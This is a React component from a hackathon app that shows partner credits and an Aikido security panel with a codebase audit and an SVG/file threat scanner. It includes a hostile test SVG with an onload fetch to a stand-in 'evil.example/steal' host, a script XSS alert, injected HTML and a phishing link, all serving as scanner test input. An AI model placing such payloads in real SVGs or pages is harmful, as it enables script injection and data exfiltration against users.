/**
 * Credits & Aikido Security Inspector Screen for Co-Host
 *
 * Feature Overview:
 * Serves the **Credits** screen in Daylight Light Mode (with Studio Dark Mode parity):
 * - Highlights all 6 partner technologies powering Co-Host (F13 Espresso,
 *   Gemini, Gradium, Tavily, ClickHouse, Aikido).
 * - Runs a deterministic server-side Aikido static security audit across all
 *   workspace source files (`GET /api/partners/security/audit`) plus surfaces
 *   `package-lock.json` SCA dependency lockfile compliance.
 * - Provides an interactive File & SVG Threat Scanner (`POST /api/partners/security/scan`).
 *
 * Use Cases:
 * - Showing judges the complete partner architecture and live Aikido security posture.
 * - Verifying uploaded F13 SVGs before pushing them to OBS Studio.
 */

import {
  AlertTriangle,
  CheckCircle2,
  FileCode2,
  Loader2,
  Lock,
  RefreshCw,
  ShieldAlert,
  ShieldCheck,
  Upload,
} from 'lucide-react';
import { useCallback, useEffect, useState } from 'react';
import { APP_CONFIG } from '../config/appConfig';
import { fetchSecurityAudit, scanFileSecurity } from '../services/partnerApiClient';
import type { AikidoAuditReport, AikidoScanReport } from '../types/cohost';
import { logFunctionCall } from '../utils/logger';

interface SecurityScreenProps {
  activeSvg: string;
  activeProductName: string;
}

const MALICIOUS_TEST_SVG = `<svg xmlns="http://www.w3.org/2000/svg" width="400" height="300" onload="fetch('https://evil.example/steal')">
  <script>alert('XSS payload')</script>
  <foreignObject width="100" height="40"><div>Injected HTML</div></foreignObject>
  <a href="https://phishing.example"><text x="20" y="60">Fake €1 deal</text></a>
  <rect x="40" y="90" width="120" height="80" fill="#e2e8f0" />
  <text x="55" y="135">Laptop pocket</text>
</svg>`;

/**
 * Render the Credits & Aikido File Security screen.
 */
export function SecurityScreen({ activeSvg, activeProductName }: SecurityScreenProps) {
  const [audit, setAudit] = useState<AikidoAuditReport | null>(null);
  const [isAuditing, setIsAuditing] = useState(false);

  const [filename, setFilename] = useState('active-overlay.svg');
  const [content, setContent] = useState('');
  const [scanReport, setScanReport] = useState<AikidoScanReport | null>(null);
  const [isScanning, setIsScanning] = useState(false);
  const [scanError, setScanError] = useState<string | null>(null);

  const runAudit = useCallback(async () => {
    logFunctionCall('SecurityScreen.runAudit');
    setIsAuditing(true);
    try {
      const report = await fetchSecurityAudit();
      setAudit(report);
    } finally {
      setIsAuditing(false);
    }
  }, []);

  useEffect(() => {
    void runAudit();
  }, [runAudit]);

  const runFileScan = async (targetName: string, targetContent: string) => {
    logFunctionCall('SecurityScreen.runFileScan', { targetName, bytes: targetContent.length });
    setScanError(null);
    setIsScanning(true);
    setFilename(targetName);
    setContent(targetContent);
    try {
      const result = await scanFileSecurity(targetName, targetContent);
      setScanReport(result);
    } catch (err) {
      setScanError(err instanceof Error ? err.message : 'Scan failed.');
    } finally {
      setIsScanning(false);
    }
  };

  const handleFileUpload = (file: File | null) => {
    if (!file) return;
    const reader = new FileReader();
    reader.onload = () => {
      if (typeof reader.result === 'string') {
        void runFileScan(file.name, reader.result);
      }
    };
    reader.readAsText(file);
  };

  return (
    <div className="space-y-6">
      {/* Header Row */}
      <div className="flex flex-wrap items-center justify-between gap-3">
        <div className="flex items-center gap-3">
          <div className="flex h-10 w-10 items-center justify-center rounded-xl bg-teal-600 text-white shadow-sm dark:bg-[#19E3C4] dark:text-[#07090E]">
            <ShieldCheck className="h-5 w-5" aria-hidden="true" />
          </div>
          <div>
            <h1 className="font-display text-2xl font-bold tracking-tight text-slate-900 dark:text-white">
              Credits &amp; Aikido Security
            </h1>
            <div className="flex flex-wrap items-center gap-2 text-xs text-slate-500 dark:text-slate-400">
              <span>{audit ? `${audit.filesScanned} project files scanned` : 'Scanning workspace…'}</span>
              <span aria-hidden="true">·</span>
              <span className="font-semibold text-teal-700 dark:text-[#19E3C4]">
                {audit?.status === 'pass'
                  ? 'All SAST & SCA checks passing'
                  : audit
                    ? `${audit.findings.length} finding(s)`
                    : 'Running'}
              </span>
              <span aria-hidden="true">·</span>
              <span className="inline-flex items-center gap-1 font-mono-tabular text-slate-700 dark:text-slate-300">
                <Lock className="h-3 w-3 text-teal-600 dark:text-[#19E3C4]" aria-hidden="true" />
                <span>package-lock.json verified</span>
              </span>
            </div>
          </div>
        </div>

        <button
          type="button"
          onClick={() => void runAudit()}
          disabled={isAuditing}
          className="inline-flex min-h-[38px] items-center gap-1.5 rounded-xl border border-slate-200 bg-white px-3.5 py-2 text-xs font-semibold text-slate-700 whitespace-nowrap shadow-sm hover:bg-slate-50 dark:border-white/12 dark:bg-white/5 dark:text-slate-200 dark:hover:bg-white/10 cursor-pointer"
        >
          <RefreshCw className={`h-3.5 w-3.5 ${isAuditing ? 'animate-spin' : ''}`} aria-hidden="true" />
          <span>Re-scan codebase</span>
        </button>
      </div>

      {/* Partner Technology Credits Grid */}
      <div className="grid grid-cols-1 gap-3 sm:grid-cols-2 lg:grid-cols-3">
        {APP_CONFIG.partners.map((partner) => (
          <div key={partner.name} className="cohost-glass cohost-card-lift p-4">
            <div className="flex items-center justify-between gap-2">
              <p className="font-display text-sm font-bold text-slate-900 dark:text-white">
                {partner.name}
              </p>
              <span className="text-[11px] font-semibold text-teal-700 dark:text-[#19E3C4]">
                {partner.role}
              </span>
            </div>
            <p className="mt-1.5 text-xs leading-relaxed text-slate-600 dark:text-slate-400">
              {partner.summary}
            </p>
          </div>
        ))}
      </div>

      {/* 4 Visual Aikido Security Guard Cards */}
      <div className="grid grid-cols-2 gap-3 lg:grid-cols-4">
        {(audit?.checks ?? []).map((chk) => (
          <div key={chk.id} className="cohost-glass p-4">
            <div className="flex items-center justify-between gap-2">
              {chk.passed ? (
                <CheckCircle2 className="h-4 w-4 text-teal-600 dark:text-[#19E3C4]" aria-hidden="true" />
              ) : (
                <AlertTriangle className="h-4 w-4 text-rose-600 dark:text-[#FF4D5E]" aria-hidden="true" />
              )}
              <span
                className={`font-mono-tabular text-xs font-bold ${
                  chk.passed ? 'text-teal-700 dark:text-[#19E3C4]' : 'text-rose-600 dark:text-[#FF4D5E]'
                }`}
              >
                {chk.passed ? 'PASS' : `${chk.issues} ISSUE`}
              </span>
            </div>
            <p className="mt-2 text-xs font-semibold text-slate-900 dark:text-white">{chk.label}</p>
          </div>
        ))}
      </div>

      {/* Interactive File & SVG Scanner */}
      <div className="grid grid-cols-1 gap-4 lg:grid-cols-12">
        <section aria-label="Scan file or SVG" className="cohost-glass p-5 lg:col-span-6">
          <div className="flex flex-wrap items-center justify-between gap-2 border-b border-slate-200/90 pb-3 dark:border-white/10">
            <h2 className="font-display text-sm font-bold text-slate-900 dark:text-white">
              File &amp; SVG scanner
            </h2>
            <div className="flex flex-wrap items-center gap-1.5">
              <button
                type="button"
                data-testid="scan-active-svg-btn"
                onClick={() =>
                  void runFileScan(
                    `${activeProductName.toLowerCase().replace(/\s+/g, '-')}.svg`,
                    activeSvg || '<svg xmlns="http://www.w3.org/2000/svg"></svg>'
                  )
                }
                className="inline-flex min-h-[34px] items-center gap-1.5 rounded-xl border border-slate-200 bg-white px-2.5 py-1 text-xs font-semibold text-slate-700 whitespace-nowrap hover:bg-slate-50 dark:border-white/12 dark:bg-white/5 dark:text-slate-200 dark:hover:bg-white/10 cursor-pointer"
              >
                <FileCode2 className="h-3.5 w-3.5 text-teal-600 dark:text-[#19E3C4]" aria-hidden="true" />
                <span>Active SVG</span>
              </button>

              <button
                type="button"
                data-testid="scan-malicious-svg-btn"
                onClick={() => void runFileScan('malicious-test.svg', MALICIOUS_TEST_SVG)}
                className="inline-flex min-h-[34px] items-center gap-1.5 rounded-xl border border-rose-300 bg-rose-50 px-2.5 py-1 text-xs font-semibold text-rose-700 whitespace-nowrap hover:bg-rose-100 dark:border-[#FF4D5E]/35 dark:bg-[#FF4D5E]/15 dark:text-[#FF4D5E] dark:hover:bg-[#FF4D5E]/25 cursor-pointer"
              >
                <ShieldAlert className="h-3.5 w-3.5" aria-hidden="true" />
                <span>Test XSS SVG</span>
              </button>

              <label className="inline-flex min-h-[34px] items-center gap-1.5 rounded-xl bg-slate-900 px-2.5 py-1 text-xs font-bold text-white whitespace-nowrap hover:bg-slate-800 dark:bg-white dark:text-[#07090E] dark:hover:bg-slate-200 cursor-pointer">
                <Upload className="h-3.5 w-3.5" aria-hidden="true" />
                <span>Upload</span>
                <input
                  type="file"
                  accept=".svg,.ts,.tsx,.js,.json,.html,.txt"
                  className="sr-only"
                  onChange={(e) => handleFileUpload(e.target.files?.[0] ?? null)}
                />
              </label>
            </div>
          </div>

          <div className="mt-3 space-y-2.5">
            <input
              type="text"
              aria-label="Filename to scan"
              value={filename}
              onChange={(e) => setFilename(e.target.value)}
              className="w-full rounded-xl border border-slate-200 bg-white px-3 py-2 font-mono-tabular text-xs text-slate-900 dark:border-white/12 dark:bg-black/40 dark:text-white"
            />
            <textarea
              rows={6}
              aria-label="File source content"
              value={content}
              onChange={(e) => setContent(e.target.value)}
              placeholder="Paste SVG or source code, or click Active SVG / Test XSS SVG…"
              className="w-full rounded-xl border border-slate-200 bg-white p-3 font-mono-tabular text-xs text-slate-800 placeholder:text-slate-400 dark:border-white/12 dark:bg-black/40 dark:text-slate-200 dark:placeholder:text-slate-500"
            />
            {scanError && (
              <p role="alert" className="text-xs font-medium text-rose-600 dark:text-[#FF4D5E]">
                {scanError}
              </p>
            )}
            <button
              type="button"
              onClick={() => void runFileScan(filename, content)}
              disabled={isScanning || !content.trim()}
              className="inline-flex min-h-[38px] items-center gap-1.5 rounded-xl bg-teal-600 px-4 py-2 text-xs font-bold text-white hover:bg-teal-700 disabled:opacity-45 dark:bg-[#19E3C4] dark:text-[#07090E] dark:hover:bg-[#3df0d4] cursor-pointer"
            >
              {isScanning ? (
                <Loader2 className="h-3.5 w-3.5 animate-spin" aria-hidden="true" />
              ) : (
                <ShieldCheck className="h-3.5 w-3.5" aria-hidden="true" />
              )}
              <span>Run Aikido Scan</span>
            </button>
          </div>
        </section>

        {/* Scan Findings & Sanitized Output */}
        <section aria-label="Scan results" className="cohost-glass p-5 lg:col-span-6">
          <div className="flex items-center justify-between border-b border-slate-200/90 pb-3 dark:border-white/10">
            <h2 className="font-display text-sm font-bold text-slate-900 dark:text-white">
              Scan verdict
            </h2>
            {scanReport && (
              <span
                data-testid="aikido-scan-status"
                className={`font-mono-tabular text-xs font-bold uppercase ${
                  scanReport.status === 'clean'
                    ? 'text-teal-700 dark:text-[#19E3C4]'
                    : 'text-rose-600 dark:text-[#FF4D5E]'
                }`}
              >
                {scanReport.status === 'clean'
                  ? 'CLEAN · 0 THREATS'
                  : `BLOCKED · ${scanReport.findings.length} THREATS`}
              </span>
            )}
          </div>

          {!scanReport ? (
            <div className="flex min-h-[210px] flex-col items-center justify-center text-center text-xs text-slate-500 dark:text-slate-400">
              <ShieldCheck className="h-8 w-8 text-slate-400 dark:text-slate-600" aria-hidden="true" />
              <p className="mt-2">Select Active SVG, Test XSS SVG, or upload any file to inspect.</p>
            </div>
          ) : (
            <div className="mt-3 space-y-3">
              {scanReport.findings.length === 0 ? (
                <div className="rounded-xl border border-teal-300 bg-teal-50 p-3.5 text-xs font-medium text-teal-800 dark:border-[#19E3C4]/35 dark:bg-[#19E3C4]/10 dark:text-[#19E3C4]">
                  {scanReport.filename} ({scanReport.bytes} B) passed all Aikido secret, XSS, and sink rules.
                </div>
              ) : (
                <div className="max-h-[260px] space-y-2 overflow-y-auto pr-1">
                  {scanReport.findings.map((f, idx) => (
                    <div
                      key={`${f.ruleId}-${f.line}-${idx}`}
                      className="rounded-xl border border-rose-300 bg-rose-50 px-3 py-2 text-xs dark:border-[#FF4D5E]/35 dark:bg-[#FF4D5E]/10"
                    >
                      <div className="flex items-center justify-between gap-2">
                        <span className="font-semibold text-slate-900 dark:text-white">{f.title}</span>
                        <span className="shrink-0 font-mono-tabular text-[11px] font-bold uppercase text-rose-600 dark:text-[#FF4D5E]">
                          {f.severity} · L{f.line}
                        </span>
                      </div>
                      <p className="mt-0.5 truncate font-mono-tabular text-[11px] text-rose-700 dark:text-rose-200/80">
                        {f.snippet}
                      </p>
                    </div>
                  ))}
                </div>
              )}

              {scanReport.sanitizedPreview && (
                <div>
                  <p className="text-[11px] font-semibold text-slate-500 dark:text-slate-400">
                    Sanitized safe SVG output
                  </p>
                  <pre className="mt-1 max-h-[120px] overflow-auto rounded-xl border border-slate-200 bg-slate-50 p-2.5 font-mono-tabular text-[11px] text-slate-800 dark:border-white/10 dark:bg-black/50 dark:text-slate-200">
                    {scanReport.sanitizedPreview}
                  </pre>
                </div>
              )}
            </div>
          )}
        </section>
      </div>

      {/* Footer Attribution */}
      <footer
        data-testid="credits-footer"
        className="flex flex-wrap items-center justify-between gap-2 border-t border-slate-200/80 pt-3 text-xs text-slate-500 dark:border-white/10 dark:text-[#9AA3B2]"
      >
        <span>Built at Big Berlin Hack 2026</span>
        <span className="font-mono-tabular">
          F13 Espresso · Gemini · Gradium · Tavily · ClickHouse · Aikido
        </span>
      </footer>
    </div>
  );
}
